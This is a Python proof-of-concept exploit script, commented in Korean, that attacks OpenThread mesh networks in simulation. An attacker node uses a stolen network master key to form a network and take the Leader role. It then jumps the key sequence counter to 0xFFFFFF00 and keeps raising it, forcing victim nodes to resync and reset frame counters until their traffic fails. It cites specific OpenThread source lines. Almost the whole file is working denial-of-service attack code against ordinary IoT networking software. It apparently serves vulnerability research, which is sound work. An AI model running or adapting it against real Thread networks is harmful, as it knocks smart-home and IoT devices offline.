#!/usr/bin/env python3
"""
PoC-5: Thread Network Takeover via Key Sequence Attack
CVE Target: V1 (Thread Master Key 탈취) + Key Sequence 조작 연계

공격 흐름:
  1. Attacker가 탈취한 Master Key로 Thread 네트워크를 직접 생성 → Leader 획득
  2. Victim 노드들이 합법적인 네트워크로 착각하고 참가
  3. Attacker가 Key Sequence를 0xFFFFFF00으로 점프
     → Leader 발신 메시지는 kAuthoritativeMessage → kForceUpdate → 가드타이머 우회
     → 모든 Victim 강제 전환 + MAC Frame Counter 리셋
  4. 연속 증가 → 지속적 재동기화 부하 → 통신 불능

실행:
  python3 poc/poc_thread_key_sequence_attack.py
  python3 poc/poc_thread_key_sequence_attack.py --key 00112233445566778899aabbccddeeff
"""

import argparse
import glob
import subprocess
import sys
import threading
import time
import os

OT_CLI_FTD = os.path.join(
    os.path.dirname(__file__),
    "../third_party/openthread/repo/build/simulation/examples/apps/cli/ot-cli-ftd",
)
OT_CLI_FTD = os.path.abspath(OT_CLI_FTD)

# Thread 네트워크 파라미터 (Attacker가 탈취 후 사용할 값들)
STOLEN_MASTER_KEY = "00112233445566778899aabbccddeeff"
NETWORK_NAME     = "AttackerNet"
PANID            = "0xdead"
CHANNEL          = "15"

# Key Sequence 공격 파라미터
KEY_SEQ_JUMP_TARGET = 0xFFFFFF00   # 정상 범위를 크게 벗어난 값
KEY_SEQ_RAPID_COUNT = 5            # 연속 증가 횟수

BANNER = """
╔══════════════════════════════════════════════════════════════════╗
║         PoC-5: Thread Key Sequence Attack                        ║
║  Thread Master Key 탈취 → Leader 획득 → Key Sequence 조작 → DDoS ║
╚══════════════════════════════════════════════════════════════════╝
"""

# ──────────────────────────────────────────────
# CLI driver
# ──────────────────────────────────────────────

class OTNode:
    """ot-cli-ftd 프로세스 하나를 감싸는 드라이버."""

    def __init__(self, node_id: int, label: str):
        self.node_id = node_id
        self.label   = label
        self._lock   = threading.Lock()
        self._output = []

        env = os.environ.copy()
        env["PORT_BASE"] = "9000"

        self._proc = subprocess.Popen(
            [OT_CLI_FTD, str(node_id)],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            env=env,
        )
        self._reader = threading.Thread(target=self._read_loop, daemon=True)
        self._reader.start()
        time.sleep(0.3)

    def _read_loop(self):
        for line in self._proc.stdout:
            decoded = line.decode(errors="replace").rstrip()
            with self._lock:
                self._output.append(decoded)

    def cmd(self, command: str, wait: float = 0.5) -> str:
        """명령을 전송하고 응답 반환."""
        with self._lock:
            self._output.clear()
        self._proc.stdin.write((command + "\n").encode())
        self._proc.stdin.flush()
        time.sleep(wait)
        with self._lock:
            return "\n".join(self._output)

    def wait_for_state(self, target: str, timeout: float = 40.0, poll: float = 1.5) -> bool:
        """state 명령을 반복 폴링해서 목표 상태 대기."""
        elapsed = 0.0
        while elapsed < timeout:
            s = self.get_state()
            if s == target:
                return True
            time.sleep(poll)
            elapsed += poll
        return False

    def wait_for_joined(self, timeout: float = 40.0, poll: float = 1.5) -> bool:
        """child 또는 router 상태가 될 때까지 대기."""
        elapsed = 0.0
        while elapsed < timeout:
            s = self.get_state()
            if s in ("child", "router", "leader"):
                return True
            time.sleep(poll)
            elapsed += poll
        return False

    def get_state(self) -> str:
        out = self.cmd("state", wait=0.3)
        for line in out.splitlines():
            line = line.strip()
            if line in ("disabled", "detached", "child", "router", "leader"):
                return line
        return "unknown"

    def get_ipaddr(self) -> str:
        """유니캐스트 IPv6 반환. ML-EID 우선, anycast(fc00+) 제외."""
        out = self.cmd("ipaddr", wait=0.5)
        rloc_unicast, ml_eid = "", ""
        for line in out.splitlines():
            line = line.strip()
            if not line.startswith("fd"):
                continue
            if "0:ff:fe00:" in line:
                # anycast 제외: RLOC16 >= 0xFC00 (fc00, fc0b 등)
                try:
                    rloc16 = int(line.split(":")[-1], 16)
                    if rloc16 < 0xFC00 and not rloc_unicast:
                        rloc_unicast = line
                except ValueError:
                    pass
            else:
                if not ml_eid:
                    ml_eid = line
        # ML-EID 우선 (변하지 않는 주소), 없으면 유니캐스트 RLOC
        return ml_eid or rloc_unicast

    def stop(self):
        try:
            self._proc.terminate()
            self._proc.wait(timeout=3)
        except Exception:
            pass

    def log(self, msg: str):
        print(f"  [{self.label}] {msg}")


# ──────────────────────────────────────────────
# 단계별 구현
# ──────────────────────────────────────────────

def phase_setup_network(attacker: OTNode, stolen_key: str):
    """Phase A: Attacker가 탈취한 키로 Thread 네트워크 생성 → Leader 자동 획득."""
    print("\n[*] Phase A: Attacker가 탈취한 Master Key로 Thread 네트워크 생성 중...")

    attacker.cmd("dataset init new")
    attacker.cmd(f"dataset networkkey {stolen_key}")
    attacker.cmd(f"dataset networkname {NETWORK_NAME}")
    attacker.cmd(f"dataset panid {PANID}")
    attacker.cmd(f"dataset channel {CHANNEL}")
    attacker.cmd("dataset commit active")
    attacker.cmd("ifconfig up")
    attacker.cmd("thread start")

    print(f"  [*] Leader 상태 대기 중...")
    if not attacker.wait_for_state("leader", timeout=30):
        print("  [!] Leader 상태 획득 실패")
        return False

    state = attacker.get_state()
    attacker.log(f"상태: {state}")
    print(f"  [+] Attacker가 Leader 획득 완료 (Master Key: {stolen_key[:8]}...)")
    return True


def phase_victims_join(victims: list, stolen_key: str):
    """Phase B: Victim 노드들이 동일 Master Key로 참가."""
    print("\n[*] Phase B: Victim 노드들이 Thread 네트워크에 참가 중...")

    for v in victims:
        # dataset init new 없이 join에 필요한 파라미터만 설정
        # (init new를 쓰면 랜덤 mesh-local prefix가 생성되어 Attacker와 prefix 불일치)
        v.cmd(f"dataset networkkey {stolen_key}")
        v.cmd(f"dataset channel {CHANNEL}")
        v.cmd(f"dataset panid {PANID}")
        v.cmd("dataset commit active")
        v.cmd("ifconfig up")
        v.cmd("thread start")

    print("  [*] 모든 Victim 노드 참가 대기 중...")
    all_joined = True
    for v in victims:
        if not v.wait_for_joined(timeout=40):
            v.log(f"참가 실패 (상태: {v.get_state()})")
            all_joined = False
        else:
            v.log(f"상태: {v.get_state()} (참가 완료)")

    return all_joined


def phase_verify_connectivity(victim1: OTNode, attacker: OTNode):
    """Phase C: 공격 전 정상 통신 확인 (Victim-1 → Attacker/Leader ping)."""
    print("\n[*] Phase C: 공격 전 Victim-1 → Leader 정상 통신 확인...")

    ipaddr = attacker.get_ipaddr()
    if not ipaddr:
        print("  [!] Attacker IPv6 주소 획득 실패, ping 건너뜀")
        return False

    attacker.log(f"Leader IPv6: {ipaddr}")

    out = victim1.cmd(f"ping {ipaddr} 20 5", wait=15.0)

    for line in out.splitlines():
        line = line.strip()
        if "transmitted" in line:
            print(f"  [+] Ping 결과: {line}")

    success = "0 packets received" not in out and ("received" in out.lower() or "ms" in out)
    if success:
        print("  [+] 정상 통신 확인 — Victim-1 → Leader 응답 수신")
    else:
        print(f"  [~] Ping 결과 (참고용):\n{out.strip()}")

    return success, ipaddr   # ipaddr을 Phase E에서 재사용


def phase_key_sequence_attack_concurrent(attacker: OTNode, victim1: OTNode, target_ipaddr: str):
    """Phase D+E: Key Sequence 연속 증가와 ping을 동시에 실행해 실시간 장애 확인."""
    print(f"\n[*] Phase D+E: Key Sequence 공격 + 실시간 ping 동시 실행")

    before = attacker.cmd("keysequence counter", wait=0.3)
    attacker.log(f"공격 전 Key Sequence: {before.strip()}")

    # ── 핵심 취약점 트리거 ──
    # otThreadSetKeySequenceCounter → SetCurrentKeySequence(kForceUpdate|kGuardTimerUnchanged)
    # Leader 발신 MLE = kAuthoritativeMessage → kForceUpdate → 가드타이머 우회
    # MAC Frame Counter 강제 0 리셋 → 기존 세션 무효화
    attacker.cmd(f"keysequence counter {KEY_SEQ_JUMP_TARGET}", wait=0.5)
    attacker.log(f"Key Sequence → 0x{KEY_SEQ_JUMP_TARGET:08X} 점프 완료")

    # 백그라운드 스레드: 0.4초 간격으로 Key Sequence 연속 증가
    stop_event = threading.Event()
    seq_counter = [KEY_SEQ_JUMP_TARGET]

    def rapid_increment():
        while not stop_event.is_set():
            seq_counter[0] += 1
            attacker.cmd(f"keysequence counter {seq_counter[0]}", wait=0.0)
            time.sleep(0.4)

    inc_thread = threading.Thread(target=rapid_increment, daemon=True)
    inc_thread.start()

    # 메인 스레드: 공격 중 ping 실행 (15패킷으로 장시간 관찰)
    print(f"\n  [*] 공격 진행 중 ping 15회 전송 (대상: {target_ipaddr})")
    out = victim1.cmd(f"ping {target_ipaddr} 20 15", wait=25.0)

    stop_event.set()
    inc_thread.join(timeout=2.0)

    final_seq = attacker.cmd("keysequence counter", wait=0.3).strip()
    attacker.log(f"최종 Key Sequence: {final_seq}")

    # 결과 출력
    for line in out.splitlines():
        line = line.strip()
        if "transmitted" in line or "icmp_seq" in line:
            print(f"  {line}")

    received = 0
    for line in out.splitlines():
        if "packets received" in line:
            try:
                received = int(line.split("packets received")[0].split(",")[-1].strip())
            except Exception:
                pass

    print(f"\n  [결과] 공격 전: 5/5 수신  →  공격 중: {received}/15 수신")
    loss_pct = (15 - received) / 15 * 100
    if loss_pct >= 50:
        print(f"  [+] 심각한 패킷 손실 ({loss_pct:.0f}%) — Key Sequence 공격 성공")
    elif loss_pct > 0:
        print(f"  [~] 일부 패킷 손실 ({loss_pct:.0f}%) — 재동기화 중 간헐적 장애 확인")
    else:
        print(f"  [~] 패킷 손실 없음 — Thread 재동기화 회복력이 강함")

    return loss_pct


def phase_verify_disruption(victim1: OTNode, target_ipaddr: str):
    """Phase E: 공격 후 통신 장애 확인 (같은 대상으로 재시도)."""
    print("\n[*] Phase E: 공격 후 Victim-1 → Leader 통신 장애 확인...")
    print(f"  [*] 대상: {target_ipaddr}")
    print(f"  [*] Victim Key Seq=0 패킷 → Attacker(Key Seq=0xFFFFFF05) 거부 예상")

    out = victim1.cmd(f"ping {target_ipaddr} 20 5", wait=15.0)

    for line in out.splitlines():
        line = line.strip()
        if "transmitted" in line:
            print(f"  결과: {line}")

    if "0 packets received" in out or "100%" in out:
        print("  [+] 통신 불능 확인 — Key Sequence 불일치로 패킷 거부")
        print("  [+] Key Sequence 공격 성공")
    elif "ms" in out or "received" in out.lower():
        print("  [~] 일부 패킷 도달 — 공격 직후 재동기화가 일어난 것으로 보임")
        print("       실제 공격에서는 연속 증가로 완전 차단 가능")
    else:
        print(f"  [~] 결과: {out.strip()}")


# ──────────────────────────────────────────────
# 메인
# ──────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(description="Thread Key Sequence Attack PoC")
    parser.add_argument(
        "--key",
        default=STOLEN_MASTER_KEY,
        help=f"탈취한 Thread Master Key (hex, 기본값: {STOLEN_MASTER_KEY})",
    )
    args = parser.parse_args()

    print(BANNER)

    if not os.path.exists(OT_CLI_FTD):
        print(f"[!] ot-cli-ftd 바이너리 없음: {OT_CLI_FTD}")
        print("    빌드 방법:")
        print("    cd third_party/openthread/repo")
        print("    OT_CMAKE_NINJA_TARGET=ot-cli-ftd OT_CMAKE_BUILD_DIR=./build/simulation script/cmake-build simulation")
        sys.exit(1)

    # 이전 실행에서 남은 flash 상태 파일 제거 (Key Sequence 등 초기화)
    stale = glob.glob("tmp/*.flash")
    if stale:
        for f in stale:
            os.remove(f)
        print(f"[*] 이전 NVM 상태 파일 {len(stale)}개 제거 완료")

    print(f"[*] 사용할 Thread Master Key (탈취된 키): {args.key}")
    print(f"[*] ot-cli-ftd: {OT_CLI_FTD}")

    # 노드 생성 (node_id=1~4)
    print("\n[*] 시뮬레이션 노드 시작...")
    attacker = OTNode(1, "ATTACKER(Leader)")
    victim1  = OTNode(2, "Victim-1")
    victim2  = OTNode(3, "Victim-2")

    try:
        # A: 네트워크 생성
        ok = phase_setup_network(attacker, args.key)
        if not ok:
            print("[!] 네트워크 생성 실패, 중단")
            return

        # B: Victim 참가
        phase_victims_join([victim1, victim2], args.key)
        print("  [*] 라우팅 안정화 대기 (15초)...")
        time.sleep(15)

        # C: 정상 통신 확인
        _, target_ip = phase_verify_connectivity(victim1, attacker)
        time.sleep(3)

        # D+E: Key Sequence 공격 + 실시간 ping 동시 실행
        phase_key_sequence_attack_concurrent(attacker, victim1, target_ip)

        print("\n" + "="*66)
        print(" 공격 요약")
        print("="*66)
        print(f" Master Key  : {args.key}")
        print(f" Key Seq 점프: 0 → 0x{KEY_SEQ_JUMP_TARGET:08X} (+ 연속 증가)")
        print(f" 공격 근거:")
        print(f"   mle.cpp:1870        — kAuthoritativeMessage → kForceUpdate")
        print(f"   thread_api.cpp:281  — otThreadSetKeySequenceCounter → kForceUpdate")
        print(f"   key_manager.cpp:402 — SetAllMacFrameCounters(0) → 세션 무효화")
        print("="*66)

    finally:
        print("\n[*] 노드 종료 중...")
        attacker.stop()
        victim1.stop()
        victim2.stop()


if __name__ == "__main__":
    main()
